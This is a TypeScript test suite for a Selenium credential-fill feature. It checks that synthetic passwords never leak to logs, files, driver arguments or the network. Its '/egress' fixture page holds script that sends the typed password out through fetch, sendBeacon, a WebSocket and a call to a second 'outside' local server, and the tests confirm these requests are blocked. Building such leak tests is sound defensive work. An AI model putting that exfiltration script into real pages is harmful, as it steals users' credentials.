import { seleniumCredentialTestTransport } from './selenium-https-credential-test-fixture'
import { createServer as createSocketServer } from 'node:net'
import { chmod, mkdir, mkdtemp, readFile, readdir, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { createHash, randomBytes } from 'node:crypto'
import { execFile } from 'node:child_process'
import { promisify } from 'node:util'
import { expect, it } from 'vitest'
import { prepareSeleniumArtifact } from './selenium'
import { seleniumCredentialOperationId } from './selenium-credential'
import {
  parseSeleniumNativeResult,
  parseSeleniumNativePolicyEvidence,
  parseSeleniumBrowserLifecycle,
} from './selenium-result'

const exec = promisify(execFile)
const s = (stepId: string, operationId: string, inputs: Record<string, string | number | boolean>) => ({
  stepId,
  operationId,
  inputs,
  version: '1' as const,
  action: { id: operationId, version: '1', definitionHash: 'sha256:' + '1'.repeat(64) },
})
const open = (route = '/') => s('open', 'browser.navigation.goto', { url: route })
const user = s('username', seleniumCredentialOperationId, { target: '#username' })
const passwordStep = s('password', seleniumCredentialOperationId, { target: '#password' })
const verify = s('verify', 'browser.assertions.text', { target: '#status', text: 'accepted' })
const scenario = (caseId: string, steps: ReturnType<typeof s>[]) => ({
  caseId,
  scenarioRevisionId: 'rev-' + caseId,
  title: caseId,
  steps,
})

it('admits target-only credential plan and rejects unsupported combinations or inline secrets', () => {
  const prepare = (steps: ReturnType<typeof s>[], changesData = true) =>
    prepareSeleniumArtifact({ cases: [scenario('case', steps)], changesData })
  const good = prepare([open(), user, passwordStep, verify])
  const artifacts = good.files
  expect(artifacts.find(f => f.path === 'actions.cjs')?.source).toContain('appraise-native-credential-custody: v1')
  expect(artifacts.find(f => f.path === 'reporter.cjs')?.source).toContain(
    'Credential-protected native action or runner error.',
  )
  expect(good.entrypoint).toContain('--test-reporter=./reporter.cjs')
  for (const f of artifacts.filter(f => f.path.endsWith('.cjs')))
    expect(() => new Function(f.source), f.path).not.toThrow()
  for (const extra of [
    s('inline', seleniumCredentialOperationId, { target: '#password', value: 'must-not-inline' }),
    s('screen', 'browser.data.diagnostics.capture.page.screenshot', { variableName: 'secret' }),
    s('click', 'browser.mouse.click', { target: '#submit' }),
    s('navigate', 'browser.navigation.goto', { url: '/next' }),
    s('store', 'browser.data.storage.store.element.text', { elementName: '#echo', variableName: 'secret' }),
  ])
    expect(() => prepare([open(), passwordStep, extra])).toThrow()
  expect(() => prepare([open(), passwordStep], false)).toThrow()
  expect(prepare([open(), verify]).files.find(f => f.path === 'actions.cjs')?.source).not.toContain(
    'appraise-native-credential-custody',
  )
})

it('projects credential-safe native assertion after terminal-before-diagnostics ordering', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'selenium-credential-reporter-'))
  try {
    const artifact = prepareSeleniumArtifact({
      cases: [scenario('case', [open(), passwordStep, verify])],
      changesData: true,
    })
    const reporter = artifact.files.find(f => f.path === 'reporter.cjs')!
    await writeFile(path.join(root, 'reporter.cjs'), reporter.source)
    await writeFile(
      path.join(root, 'fixture.test.cjs'),
      `
      const {test}=require('node:test')
      test('case: synthetic',t=>{
        t.diagnostic('APPRAISE_SELENIUM_STEP '+JSON.stringify({caseId:'case',stepId:'open',status:'passed',durationMs:1}))
        t.diagnostic('APPRAISE_SELENIUM_STEP '+JSON.stringify({caseId:'case',stepId:'verify',status:'failed',error:'secret-probe-not-to-serialize',durationMs:1}))
        throw Error('Step verify failed: Credential-protected native action or runner error.')
      })
    `,
    )
    const result = await exec(process.execPath, ['--test', '--test-reporter=./reporter.cjs', 'fixture.test.cjs'], {
      cwd: root,
    }).then(
      r => ({ ...r, code: 0 }),
      e => ({ stdout: String(e.stdout), stderr: String(e.stderr), code: e.code }),
    )
    expect(result.code).toBe(1)
    expect(result.stdout.includes('secret-probe-not-to-serialize')).toBe(false)
    expect(
      parseSeleniumNativeResult({
        reportText: result.stdout,
        exitCode: 1,
        expectedCases: [{ caseId: 'case', stepIds: ['open', 'verify'] }],
      }).cases[0],
    ).toMatchObject({
      status: 'failed',
      steps: [{ status: 'passed' }, { status: 'failed', error: 'Credential-protected native action or runner error.' }],
    })
  } finally {
    await rm(root, { recursive: true, force: true })
  }
})

async function filesBelow(dir: string): Promise<string[]> {
  const files: string[] = []
  for (const entry of await readdir(dir, { withFileTypes: true })) {
    if (entry.name === 'node_modules') continue
    const file = path.join(dir, entry.name)
    if (entry.isDirectory()) files.push(...(await filesBelow(file)))
    else if (entry.isFile()) files.push(file)
  }
  return files
}

const credentialTransports = [
  { ownedHttps: false, protocol: 'HTTP' },
  ...(process.env.APPRAISE_SE_OWNED_HTTPS_PROOF === '1' ? [{ ownedHttps: true, protocol: 'HTTPS' }] : []),
]
it
  .skipIf(
    process.env.APPRAISE_SE_OWNED_HTTPS_PROOF !== '1' &&
      (!process.env.CHROME_BIN || !process.env.CHROMEDRIVER_PATH || process.platform === 'win32'),
  )
  .each(credentialTransports)(
  'fills synthetic $protocol native Selenium credentials under shield; zero egress, no secret logs/files, honest fail and cancellation',
  async ({ ownedHttps }) => {
    const transport = await seleniumCredentialTestTransport(ownedHttps)
    const root = await mkdtemp(path.join(tmpdir(), 'selenium-credential-'))
    const username = 'synthetic_user_' + randomBytes(8).toString('hex'),
      password = 'Synthetic!' + randomBytes(12).toString('hex'),
      wrong = 'Wrong!' + randomBytes(12).toString('hex'),
      token = randomBytes(32).toString('hex')
    const modeId = 'fixture-environment'
    const secrets = [username, password, wrong, token]
    if (ownedHttps) {
      const directory = transport.environment.APPRAISE_NATIVE_HTTPS_DIRECTORY
      secrets.push(directory, await readFile(path.join(directory, 'private-key.pem'), 'utf8'))
    }
    const noSecret = (value: string | Buffer, label: string) => {
      for (const secret of secrets) expect(Buffer.from(value).includes(Buffer.from(secret)), label).toBe(false)
    }
    const digest = createHash('sha256')
      .update(username + '\0' + password)
      .digest('hex')
    const brokerPath = path.join(root, 'credential.sock'),
      lifePath = path.join(root, 'life.sock'),
      cancelPath = path.join(root, 'cancel'),
      auditPath = path.join(root, 'driver-audit.txt')
    // Wrapper audits only the owned ChromeDriver child command-line hashes and
    // environment variable names, then execs the actual installed ChromeDriver
    // in the same process. It never prints or stores runtime credential values.
    const driver = process.env.CHROMEDRIVER_PATH!
    const wrapper = path.join(root, 'driver-wrapper')
    const quoted = (value: string) => "'" + value.replace(/'/g, "'\\''") + "'"
    const hashes = secrets.map(value => createHash('sha256').update(value).digest('hex'))
    await writeFile(
      wrapper,
      `#!/bin/sh
  clean=1
  for var in APPRAISE_ENV_USERNAME APPRAISE_ENV_PASSWORD APPRAISE_NATIVE_CREDENTIAL_TOKEN APPRAISE_NATIVE_CREDENTIAL_SOCKET APPRAISE_NATIVE_HTTPS_POLICY APPRAISE_NATIVE_HTTPS_DIRECTORY APPRAISE_NATIVE_HTTPS_TRUST_HASH FIXTURE_SECRET_ALIAS; do
   if printenv "$var" >/dev/null 2>&1; then clean=0; fi
  done
  for arg in "$@"; do
   h=$(printf '%s' "$arg"|sha256sum|cut -d' ' -f1)
   case "$h" in ${hashes.join('|')}) clean=0;; esac
  done
  printf '%s\\n' "$clean" >> ${quoted(auditPath)}
  exec ${quoted(driver)} "$@"
  `,
      { mode: 0o700 },
    )
    await chmod(wrapper, 0o700)
    let pageHits = 0,
      wrongTransportHits = 0,
      leakHits = 0,
      outsideHits = 0
    const outside = transport.createServer((_req, res) => {
      outsideHits++
      res.end('outside')
    })
    await new Promise<void>(resolve => outside.listen(0, '127.0.0.1', resolve))
    const outer = outside.address()
    if (!outer || typeof outer === 'string') throw Error('No external fixture')
    const server = transport.createServer((req, res) => {
      if (ownedHttps !== ('encrypted' in req.socket && req.socket.encrypted === true)) wrongTransportHits++
      if (req.url?.startsWith('/leak')) {
        leakHits++
        res.end('must not hit')
        return
      }
      if (req.url === '/favicon.ico') {
        res.writeHead(204).end()
        return
      }
      pageHits++
      const egress = req.url === '/egress'
      res.setHeader('Content-Type', 'text/html')
      res.end(`<!doctype html><input id="username" type="text" autocomplete="username" oninput="update(event)">
     <input id="password" type="password" oninput="update(event)"><input id="comment" type="text"><p id="status">waiting</p><p id="echo"></p>
     <script>async function update(event){const u=document.getElementById('username').value,p=document.getElementById('password').value;document.getElementById('echo').textContent=p;
     ${egress ? `if(event.target.id==='password'&&p.length===${password.length}&&!window.sent){window.sent=true;fetch('/leak?q='+encodeURIComponent(p)).catch(()=>{});fetch('/leak',{method:'POST',headers:{'Content-Type':'text/plain'},body:p}).catch(()=>{});navigator.sendBeacon('/leak',p);fetch('${transport.protocol}//127.0.0.1:${outer.port}/leak?q='+encodeURIComponent(p)).catch(()=>{});try{const socket=new WebSocket('${ownedHttps ? 'wss:' : 'ws:'}//'+location.host+'/leak');socket.onopen=()=>socket.send(p)}catch{}}` : ''}
     const hash=Array.from(new Uint8Array(await crypto.subtle.digest('SHA-256',new TextEncoder().encode(u+'\\0'+p))),x=>x.toString(16).padStart(2,'0')).join('');
     document.getElementById('status').textContent=hash===${JSON.stringify(digest)}?'accepted':'rejected'}</script>`)
    })
    server.on('upgrade', (_request, socket) => {
      leakHits++
      socket.destroy()
    })
    let brokerBehavior: 'good' | 'wrong' | 'malformed' | 'hold' = 'good'
    let expectedCase = 'case',
      origin = ''
    let replyAt = 0
    const requests: Array<{ caseId: string; requestId: string; valid: boolean }> = []
    const lifecycle: Array<{ type: string; id: string }> = []
    let brokerUsed = false
    const broker = createSocketServer(socket => {
      let input = ''
      socket.setEncoding('utf8')
      socket.on('error', () => {})
      socket.on('data', chunk => {
        input += chunk
        if (!input.endsWith('\n')) return
        try {
          const r = JSON.parse(input)
          const valid =
            Object.keys(r).sort().join(',') === 'caseId,environmentId,origin,requestId,token,version' &&
            r.version === 1 &&
            r.token === token &&
            r.caseId === expectedCase &&
            r.environmentId === modeId &&
            r.origin === origin &&
            /^[0-9a-f-]{36}$/.test(r.requestId) &&
            !brokerUsed
          brokerUsed = true
          requests.push({ caseId: r.caseId, requestId: r.requestId, valid })
          if (!valid) {
            socket.end('{}\n')
            return
          }
          if (brokerBehavior === 'hold') return
          const response = {
            version: 1,
            requestId: r.requestId,
            username,
            password: brokerBehavior === 'wrong' ? wrong : password,
            ...(brokerBehavior === 'malformed' ? { extra: true } : {}),
          }
          replyAt = Date.now()
          socket.end(JSON.stringify(response) + '\n')
        } catch {
          socket.destroy()
        }
      })
    })
    const life = createSocketServer(socket => {
      let data = ''
      socket.setEncoding('utf8')
      socket.on('data', chunk => {
        data += chunk
        if (data.endsWith('\n')) {
          const event = JSON.parse(data)
          lifecycle.push(event)
          socket.end(JSON.stringify({ type: 'ack', id: event.id }) + '\n')
        }
      })
    })
    try {
      await Promise.all([
        new Promise<void>(r => server.listen(0, '127.0.0.1', r)),
        new Promise<void>(r => broker.listen(brokerPath, r)),
        new Promise<void>(r => life.listen(lifePath, r)),
      ])
      const address = server.address()
      if (!address || typeof address === 'string') throw Error('No target fixture')
      origin = transport.protocol + '//127.0.0.1:' + address.port
      const shared = prepareSeleniumArtifact({
        cases: [
          scenario('case', [
            open(),
            user,
            passwordStep,
            s('wait-status', 'browser.synchronization.wait.for.element.text', {
              elementName: '#status',
              expectedText: 'accepted',
            }),
            verify,
          ]),
        ],
        changesData: true,
      })
      const installAt = path.join(root, 'deps')
      await mkdir(installAt)
      for (const file of shared.files.filter(f => f.path.startsWith('package')))
        await writeFile(path.join(installAt, file.path), file.source)
      await exec('npm', ['ci', '--ignore-scripts', '--no-audit', '--no-fund'], { cwd: installAt, timeout: 120000 })
      async function run(
        name: string,
        artifact = shared,
        caseData = scenario('case', [
          open(),
          user,
          passwordStep,
          s('wait-status', 'browser.synchronization.wait.for.element.text', {
            elementName: '#status',
            expectedText: 'accepted',
          }),
          verify,
        ]),
        configuration: {
          managed?: boolean
          behavior?: typeof brokerBehavior
          environment?: Record<string, string>
          cancel?: 'pending' | 'after-fill'
          tap?: boolean
        } = {},
      ) {
        const cwd = path.join(root, name)
        await mkdir(cwd)
        for (const file of artifact.files) {
          noSecret(file.source, 'retained source')
          const target = path.join(cwd, file.path)
          await mkdir(path.dirname(target), { recursive: true })
          await writeFile(target, file.source)
        }
        const managed = configuration.managed !== false
        brokerBehavior = configuration.behavior ?? 'good'
        brokerUsed = false
        expectedCase = caseData.caseId
        replyAt = 0
        const startRequests = requests.length,
          startLife = lifecycle.length,
          startPages = pageHits,
          startLeak = leakHits,
          startOutside = outsideHits
        await rm(cancelPath, { force: true })
        const env = {
          ...process.env,
          NODE_PATH: path.join(installAt, 'node_modules'),
          NODE_OPTIONS: '',
          NODE_DEBUG: '',
          DEBUG: '',
          SELENIUM_DEBUG: '',
          CHROMEDRIVER_VERBOSE: '',
          CHROME_LOG_FILE: '',
          APPRAISE_BASE_URL: origin,
          APPRAISE_ALLOW_CHANGES: 'true',
          APPRAISE_NATIVE_POLICY: '1',
          APPRAISE_NATIVE_ALLOW_MUTATIONS: '',
          APPRAISE_NATIVE_PERMISSION_MODE: '',
          APPRAISE_NATIVE_CREDENTIAL_MODE: managed ? transport.credentialMode : 'isolated-dom-v1',
          ...transport.environment,
          APPRAISE_NATIVE_CREDENTIAL_SOCKET: managed ? brokerPath : '',
          APPRAISE_NATIVE_CREDENTIAL_TOKEN: managed ? token : '',
          APPRAISE_NATIVE_CREDENTIAL_ENVIRONMENT_ID: managed ? modeId : '',
          APPRAISE_ENV_USERNAME: managed ? '' : username,
          APPRAISE_ENV_PASSWORD: managed ? '' : configuration.behavior === 'wrong' ? wrong : password,
          APPRAISE_NATIVE_LIFECYCLE_SOCKET: managed ? lifePath : '',
          APPRAISE_NATIVE_CANCEL_FILE: configuration.cancel ? cancelPath : '',
          CHROMEDRIVER_PATH: wrapper,
          FIXTURE_SECRET_ALIAS: password,
          ...configuration.environment,
        }
        const args = artifact.entrypoint
          .slice(1)
          .map(arg => (configuration.tap && arg === '--test-reporter=./reporter.cjs' ? '--test-reporter=tap' : arg))
        const pending = exec(process.execPath, args, { cwd, env, timeout: 45000, maxBuffer: 8 * 1024 * 1024 }).then(
          r => ({ ...r, code: 0 }),
          e => ({ code: e.code, stdout: String(e.stdout), stderr: String(e.stderr) }),
        )
        if (configuration.cancel) {
          const deadline = Date.now() + 15000
          while (requests.length === startRequests && Date.now() < deadline) await new Promise(r => setTimeout(r, 20))
          expect(requests.length).toBe(startRequests + 1)
          if (configuration.cancel === 'after-fill') {
            while (!replyAt && Date.now() < deadline) await new Promise(r => setTimeout(r, 20))
            await new Promise(r => setTimeout(r, 1200))
          }
          await writeFile(cancelPath, 'stop', { mode: 0o600 })
        }
        const result = await pending
        noSecret(result.stdout, 'native stdout')
        noSecret(result.stderr, 'native stderr')
        for (const file of artifact.files) expect(await readFile(path.join(cwd, file.path), 'utf8')).toBe(file.source)
        for (const f of await filesBelow(cwd)) noSecret(await readFile(f), 'retained runtime file')
        expect(leakHits).toBe(startLeak)
        expect(outsideHits).toBe(startOutside)
        const brokerRequests = requests.slice(startRequests)
        expect(brokerRequests.every(r => r.valid)).toBe(true)
        const receipts = lifecycle.slice(startLife)
        if (configuration.tap)
          return { result, brokerRequests, pages: pageHits - startPages, caseResult: null, policy: null, receipts }
        const input = {
          reportText: result.stdout,
          exitCode: result.code,
          expectedCases: [{ caseId: caseData.caseId, stepIds: caseData.steps.map(step => step.stepId) }],
          ...(transport.trustHash ? { expectedHttpsTrustHash: transport.trustHash } : {}),
        }
        const caseResult = parseSeleniumNativeResult(input).cases[0],
          policy = parseSeleniumNativePolicyEvidence(input)[0].policy
        if (receipts.length) {
          expect(receipts.map(e => e.type)).toEqual(['launch', 'closed'])
          expect(receipts[0].id).toBe(receipts[1].id)
          expect(parseSeleniumBrowserLifecycle(input)[0].events).toEqual([
            'launch-intent',
            'session-created',
            'driver-quit-completed',
          ])
        }
        return { result, brokerRequests, pages: pageHits - startPages, caseResult, policy, receipts }
      }
      const good = await run('managed')
      expect(good.result.code).toBe(0)
      expect(good.caseResult?.status).toBe('passed')
      expect(good.brokerRequests).toHaveLength(1)
      expect(good.receipts).toHaveLength(2)
      expect(good.policy).toMatchObject({
        scope: transport.domScope,
        credentialMode: transport.credentialMode,
        ...(transport.trustHash ? { tlsTrustHash: transport.trustHash } : {}),
        credentialFillCount: 2,
        credentialRequestId: good.brokerRequests[0].requestId,
      })
      const portable = await run('exported', shared, undefined, { managed: false })
      if (ownedHttps) {
        expect(portable.result.code).toBe(1)
        expect(portable.caseResult?.status).toBe('error')
        expect(portable.policy).toBeNull()
        expect(portable.pages).toBe(0)
        expect(portable.brokerRequests).toHaveLength(0)
        expect(portable.receipts).toHaveLength(0)
        // Same exact source copied into a second directory, managed via private broker.
        const retainedExport = await run('exported-managed-copy', shared)
        expect(retainedExport.caseResult?.status, retainedExport.result.stdout).toBe('passed')
        expect(retainedExport.policy).toMatchObject({
          scope: transport.domScope,
          credentialMode: transport.credentialMode,
          tlsTrustHash: transport.trustHash,
        })
      } else {
        expect(portable.result.code).toBe(0)
        expect(portable.caseResult?.status).toBe('passed')
        expect(portable.brokerRequests).toHaveLength(0)
        expect(portable.policy).toMatchObject({
          scope: 'http-loopback-credential-dom-v1',
          credentialMode: 'isolated-dom-v1',
          credentialFillCount: 2,
        })
      }
      const wrongCase = scenario('wrong', [open(), user, passwordStep, verify])
      const wrongArtifact = prepareSeleniumArtifact({ cases: [wrongCase], changesData: true })
      const failed = await run('wrong', wrongArtifact, wrongCase, { behavior: 'wrong' })
      expect(failed.result.code).toBe(1)
      expect(failed.caseResult?.status, failed.result.stdout).toBe('failed')
      expect(failed.caseResult?.steps.at(-1)).toMatchObject({
        status: 'failed',
        error: 'Credential-protected native action or runner error.',
      })
      expect(failed.policy).toMatchObject({ credentialFillCount: 2 })
      const leakCase = scenario('leak', [
        open(),
        user,
        passwordStep,
        s('wrong-value', 'browser.assertions.value', { target: '#password', value: 'not-the-value' }),
      ])
      const leakArtifact = prepareSeleniumArtifact({ cases: [leakCase], changesData: true })
      const leak = await run('value-assertion', leakArtifact, leakCase)
      expect(leak.caseResult?.status, leak.result.stdout).toBe('failed')
      expect(leak.caseResult?.steps.at(-1)?.error).toBe('Credential-protected native action or runner error.')
      const tap = await run('tap-value-assertion', leakArtifact, leakCase, { tap: true })
      expect(tap.result.code).toBe(1)
      const egressCase = scenario('egress', [open('/egress'), user, passwordStep, verify])
      const egress = await run(
        'egress',
        prepareSeleniumArtifact({ cases: [egressCase], changesData: true }),
        egressCase,
      )
      expect(egress.caseResult?.status).toBe('error')
      expect(egress.policy).toBeNull()
      expect(egress.receipts).toHaveLength(2)
      const missingCase = scenario('missing-field', [
        open(),
        s('comment', seleniumCredentialOperationId, { target: '#comment' }),
      ])
      const missing = await run(
        'invalid-field',
        prepareSeleniumArtifact({ cases: [missingCase], changesData: true }),
        missingCase,
      )
      expect(missing.caseResult?.status).toBe('error')
      expect(missing.brokerRequests).toHaveLength(0)
      const malformed = await run('malformed-broker', shared, undefined, { behavior: 'malformed' })
      expect(malformed.caseResult?.status).toBe('error')
      expect(malformed.brokerRequests).toHaveLength(1)
      expect(malformed.policy).toBeNull()
      const cancelled = await run('cancel-pending', shared, undefined, { behavior: 'hold', cancel: 'pending' })
      expect(cancelled.caseResult?.status).toBe('error')
      expect(cancelled.receipts).toHaveLength(2)
      expect(cancelled.policy).toBeNull()
      const waitCase = scenario('wait', [
        open(),
        user,
        passwordStep,
        s('wait', 'browser.waits.timeout', { timeout: 12000 }),
        verify,
      ])
      const cancelledAfter = await run(
        'cancel-after-fill',
        prepareSeleniumArtifact({ cases: [waitCase], changesData: true }),
        waitCase,
        { cancel: 'after-fill' },
      )
      expect(cancelledAfter.caseResult?.steps.map(step => step.status)).toEqual([
        'passed',
        'passed',
        'passed',
        'error',
        'skipped',
      ])
      expect(cancelledAfter.receipts).toHaveLength(2)
      expect(cancelledAfter.policy).toBeNull()
      if (ownedHttps) {
        const invalid = await run('invalid-trust', shared, undefined, {
          environment: { APPRAISE_NATIVE_HTTPS_TRUST_HASH: 'sha256:' + '0'.repeat(64) },
        })
        expect(invalid.caseResult?.status).toBe('error')
        expect(invalid.pages).toBe(0)
        expect(invalid.brokerRequests).toHaveLength(0)
        expect(invalid.receipts).toHaveLength(0)
        for (const [name, directory] of [
          ['untrusted-ca', process.env.APPRAISE_SE_UNTRUSTED_TLS_TEST_DIRECTORY],
          ['upstream-leaf-mismatch', process.env.APPRAISE_SE_MISMATCH_TLS_TEST_DIRECTORY],
        ] as const) {
          if (!directory) throw Error('Owned TLS negative fixture required.')
          const alternate = await seleniumCredentialTestTransport(true, directory)
          const denied = await run(name, shared, undefined, { environment: alternate.environment })
          expect(denied.caseResult?.status).toBe('error')
          expect(denied.pages).toBe(0)
          expect(denied.brokerRequests).toHaveLength(0)
          expect(denied.receipts).toHaveLength(2)
        }
        const wrongProtocol = await run('wrong-mode', shared, undefined, {
          environment: { APPRAISE_NATIVE_CREDENTIAL_MODE: 'brokered-http-loopback-v1' },
        })
        expect(wrongProtocol.caseResult?.status).toBe('error')
        expect(wrongProtocol.pages).toBe(0)
        expect(wrongProtocol.brokerRequests).toHaveLength(0)
        expect(wrongProtocol.receipts).toHaveLength(0)
      }
      for (const [name, configuration] of [
        ['managed-env-injection', { environment: { APPRAISE_ENV_PASSWORD: password } }],
        ['no-policy', { environment: { APPRAISE_NATIVE_POLICY: '' } }],
        ['permission-combo', { environment: { APPRAISE_NATIVE_PERMISSION_MODE: 'per-request-v1' } }],
        ['portable-missing', { managed: false, environment: { APPRAISE_ENV_PASSWORD: '' } }],
      ] as const) {
        const refused = await run(name, shared, undefined, configuration)
        expect(refused.caseResult?.status).toBe('error')
        expect(refused.pages).toBe(0)
        expect(refused.brokerRequests).toHaveLength(0)
        expect(refused.receipts).toHaveLength(0)
      }
      const audited = (await readFile(auditPath, 'utf8')).trim().split('\n')
      expect(audited.length).toBeGreaterThanOrEqual(9)
      expect(audited.every(row => row === '1')).toBe(true)
      expect(wrongTransportHits).toBe(0)
      expect(leakHits).toBe(0)
      expect(outsideHits).toBe(0)
      expect(new Set(requests.map(r => r.requestId)).size).toBe(requests.length)
    } finally {
      server.closeAllConnections()
      outside.closeAllConnections()
      await Promise.all([
        new Promise<void>(r => server.close(() => r())),
        new Promise<void>(r => outside.close(() => r())),
        new Promise<void>(r => broker.close(() => r())),
        new Promise<void>(r => life.close(() => r())),
      ])
      await rm(root, { recursive: true, force: true })
    }
  },
  360000,
)
